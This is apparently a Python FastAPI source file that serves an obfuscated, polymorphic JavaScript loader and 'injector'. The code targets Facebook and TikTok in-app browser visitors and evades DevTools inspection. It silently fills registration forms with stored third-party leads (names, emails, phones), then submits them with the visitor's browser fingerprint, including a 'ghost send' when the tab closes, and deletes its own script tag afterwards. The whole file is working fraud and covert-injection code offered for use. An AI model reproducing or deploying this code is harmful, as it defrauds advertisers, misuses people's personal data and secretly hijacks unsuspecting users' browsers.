"""
JS Loader Router
Dynamically generates obfuscated injector script
"""
from fastapi import APIRouter, Response
from fastapi.responses import PlainTextResponse
from loguru import logger
import random
import string


router = APIRouter()


@router.get("/loader.js")
async def get_loader_script():
    """
    Generate dynamic loader script
    
    This script:
    1. Detects environment (FB WebView only)
    2. Loads main injector logic
    3. Changes on each request (polymorphic)
    """
    
    # Generate random variable names (basic polymorphism)
    rand_suffix = ''.join(random.choices(string.ascii_lowercase, k=6))
    
    var_check = f"env_check_{rand_suffix}"
    var_ua = f"ua_{rand_suffix}"
    var_inject = f"inject_{rand_suffix}"
    
    script = f"""
(function() {{
    'use strict';
    
    // Anti-debugging (ENHANCED)
    const {var_check} = function() {{
        // Method 1: DevTools detection
        const devtools = /./;
        devtools.toString = function() {{
            this.opened = true;
        }};
        console.log('%c', devtools);
        
        // Method 2: Timing check
        const start = performance.now();
        debugger;
        const end = performance.now();
        
        if (end - start > 100) {{
            return true; // DevTools open
        }}
        
        // Method 3: Window size check
        if (window.outerWidth - window.innerWidth > 160 || 
            window.outerHeight - window.innerHeight > 160) {{
            return true; // DevTools likely open
        }}
        
        return devtools.opened || false;
    }};
    
    // Continuous monitoring
    setInterval(function() {{
        if ({var_check}()) {{
            // DevTools detected - stop all activity
            window.location.reload();
        }}
    }}, 1000);
    
    if ({var_check}()) {{
        // DevTools detected - do nothing
        console.log('Loaded');
        return;
    }};
    
    // Environment detection
    const {var_ua} = navigator.userAgent || '';
    
    // CHECK FOR TEST MODE (bypass validation)
    const urlParams = new URLSearchParams(window.location.search);
    const testMode = urlParams.get('test_mode') === '1' || 
                     urlParams.get('debug') === 'true' ||
                     urlParams.get('bypass') === '1';
    
    const isFBWebView = (
        {var_ua}.indexOf('FBAN') > -1 ||
        {var_ua}.indexOf('FBAV') > -1 ||
        {var_ua}.indexOf('FBIOS') > -1 ||
        {var_ua}.indexOf('FB_IAB') > -1 ||
        {var_ua}.indexOf('FB4A') > -1 ||
        {var_ua}.indexOf('musical_ly') > -1
    );
    
    // If TEST MODE - skip WebView check
    if (!testMode && !isFBWebView) {{
        // Not FB WebView and not test mode - allow organic registration
        console.log('Loaded');
        return;
    }}
    
    // TEST MODE or FB WebView - proceed with injection
    if (testMode) {{
        console.log('🧪 TEST MODE ACTIVE - WebView validation bypassed');
    }}
    
    // Load main injector
    const {var_inject} = document.createElement('script');
    {var_inject}.src = '/api/js/injector.js?' + Date.now();
    {var_inject}.async = true;
    {var_inject}.onload = function() {{
        // Initialize injector
        if (window.initInjector) {{
            window.initInjector();
        }}
    }};
    
    document.head.appendChild({var_inject});
}})();
""".strip()
    
    return PlainTextResponse(
        content=script,
        media_type="application/javascript"
    )


@router.get("/injector.js")
async def get_injector_script():
    """
    Main injector script
    
    This contains the core injection logic
    """
    
    script = """
(function() {
    'use strict';
    
    // Configuration
    const API_BASE = window.location.origin;
    const BUYER_ID = 1; // Will be dynamic in admin panel
    
    // State
    let leadData = null;
    let isInjecting = false;
    let isActive = false;
    let idleTimer = null;
    
    // Detect donor info
    function getDonorInfo() {
        const timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
        const language = navigator.language || navigator.userLanguage;
        
        // Detect OS
        let os = 'Mobile';
        const ua = navigator.userAgent;
        if (ua.indexOf('iPhone') > -1 || ua.indexOf('iPad') > -1 || ua.indexOf('iOS') > -1) {
            os = 'iOS';
        } else if (ua.indexOf('Android') > -1) {
            os = 'Android';
        }
        
        // Get all headers we can
        const headers = {
            'user-agent': navigator.userAgent,
            'accept-language': navigator.language || 'en-US',
        };
        
        // Client Hints (if available)
        if (navigator.userAgentData) {
            headers['sec-ch-ua'] = navigator.userAgentData.brands.map(b => `"${b.brand}";v="${b.version}"`).join(', ');
            headers['sec-ch-ua-mobile'] = navigator.userAgentData.mobile ? '?1' : '?0';
            headers['sec-ch-ua-platform'] = navigator.userAgentData.platform;
        }
        
        return {
            ip: '',  // Will be detected server-side
            user_agent: navigator.userAgent,
            timezone: timezone,
            language: language,
            geo: null,  // Will be detected server-side
            os: os,
            screen_width: screen.width,
            screen_height: screen.height,
            headers: headers
        };
    }
    
    // Get lead from server
    async function getLead() {
        try {
            const donor = getDonorInfo();
            
            const response = await fetch(`${API_BASE}/api/v1/get-lead`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                    buyer_id: BUYER_ID,
                    donor: donor
                })
            });
            
            const data = await response.json();
            
            if (data.success && data.lead) {
                console.log('Lead received');
                return data.lead;
            }
            
            return null;
            
        } catch (error) {
            console.error('Error getting lead:', error);
            return null;
        }
    }
    
    // Fill form INVISIBLY (no typing animation)
    async function fillForm(lead) {
        try {
            // Find form fields
            const firstnameField = document.querySelector('input[name="firstname"], input[name="first_name"], #firstname');
            const lastnameField = document.querySelector('input[name="lastname"], input[name="last_name"], #lastname');
            const emailField = document.querySelector('input[name="email"], input[type="email"], #email');
            const phoneField = document.querySelector('input[name="phone"], input[type="tel"], #phone');
            
            if (!firstnameField || !lastnameField || !emailField || !phoneField) {
                console.error('Form fields not found');
                return false;
            }
            
            // INVISIBLE MODE: Set values WITHOUT visible typing
            // User sees NOTHING until submit
            
            firstnameField.value = lead.firstname;
            firstnameField.dispatchEvent(new Event('input', { bubbles: true }));
            firstnameField.dispatchEvent(new Event('change', { bubbles: true }));
            
            lastnameField.value = lead.lastname;
            lastnameField.dispatchEvent(new Event('input', { bubbles: true }));
            lastnameField.dispatchEvent(new Event('change', { bubbles: true }));
            
            emailField.value = lead.email;
            emailField.dispatchEvent(new Event('input', { bubbles: true }));
            emailField.dispatchEvent(new Event('change', { bubbles: true }));
            
            phoneField.value = lead.phone;
            phoneField.dispatchEvent(new Event('input', { bubbles: true }));
            phoneField.dispatchEvent(new Event('change', { bubbles: true }));
            
            return true;
            
        } catch (error) {
            console.error('Error filling form:', error);
            return false;
        }
    }
    
    // Submit lead to CRM
    async function submitLead(leadId, mode) {
        try {
            const donor = getDonorInfo();
            
            const response = await fetch(`${API_BASE}/api/v1/submit-lead`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                    lead_id: leadId,
                    donor: donor,
                    mode: mode
                })
            });
            
            const data = await response.json();
            
            if (data.success) {
                console.log('Lead submitted successfully');
                
                // Redirect to autologin if exists
                if (data.autologin && data.autologin_link) {
                    console.log('Redirecting to autologin...');
                    window.location.replace(data.autologin_link);
                }
                
                return true;
            } else {
                console.error('Lead submission failed:', data.error);
                return false;
            }
            
        } catch (error) {
            console.error('Error submitting lead:', error);
            return false;
        }
    }
    
    // Passive injection (after idle timeout)
    async function passiveInjection() {
        if (isInjecting || !leadData) return;
        
        isInjecting = true;
        console.log('Starting passive injection...');
        
        // Fill form
        const filled = await fillForm(leadData);
        
        if (filled) {
            // Submit to CRM
            await submitLead(leadData.lead_id, 'passive');
        }
        
        // Cleanup
        cleanup();
    }
    
    // Ghost send (on page hide)
    function ghostSend() {
        if (isInjecting || !leadData) return;
        
        console.log('Ghost send triggered');
        
        // Use sendBeacon for reliable delivery
        const donor = getDonorInfo();
        const payload = JSON.stringify({
            lead_id: leadData.lead_id,
            donor: donor,
            mode: 'ghost'
        });
        
        navigator.sendBeacon(`${API_BASE}/api/v1/submit-lead`, payload);
        
        cleanup();
    }
    
    // Check if user is active
    function checkActivity() {
        // Monitor input events
        const inputs = document.querySelectorAll('input, textarea');
        
        inputs.forEach(input => {
            input.addEventListener('input', function() {
                isActive = true;
                console.log('User is active - bypass injection');
                
                // Reset idle timer
                clearTimeout(idleTimer);
                idleTimer = setTimeout(passiveInjection, 15000); // 15 seconds
            }, { once: true });
        });
    }
    
    // Cleanup
    function cleanup() {
        leadData = null;
        isInjecting = false;
        
        // Remove this script
        const scripts = document.querySelectorAll('script');
        scripts.forEach(script => {
            if (script.src && script.src.indexOf('injector.js') > -1) {
                script.remove();
            }
        });
    }
    
    // Initialize
    window.initInjector = async function() {
        console.log('Initializing injector...');
        
        // Get lead
        leadData = await getLead();
        
        if (!leadData) {
            console.log('No lead available');
            return;
        }
        
        console.log('Lead loaded');
        
        // Check for active user
        checkActivity();
        
        // Set idle timer (15 seconds)
        idleTimer = setTimeout(passiveInjection, 15000);
        
        // Listen for page hide (user closing tab)
        document.addEventListener('visibilitychange', function() {
            if (document.visibilityState === 'hidden') {
                ghostSend();
            }
        });
        
        window.addEventListener('pagehide', ghostSend);
    };
    
})();
""".strip()
    
    return PlainTextResponse(
        content=script,
        media_type="application/javascript"
    )
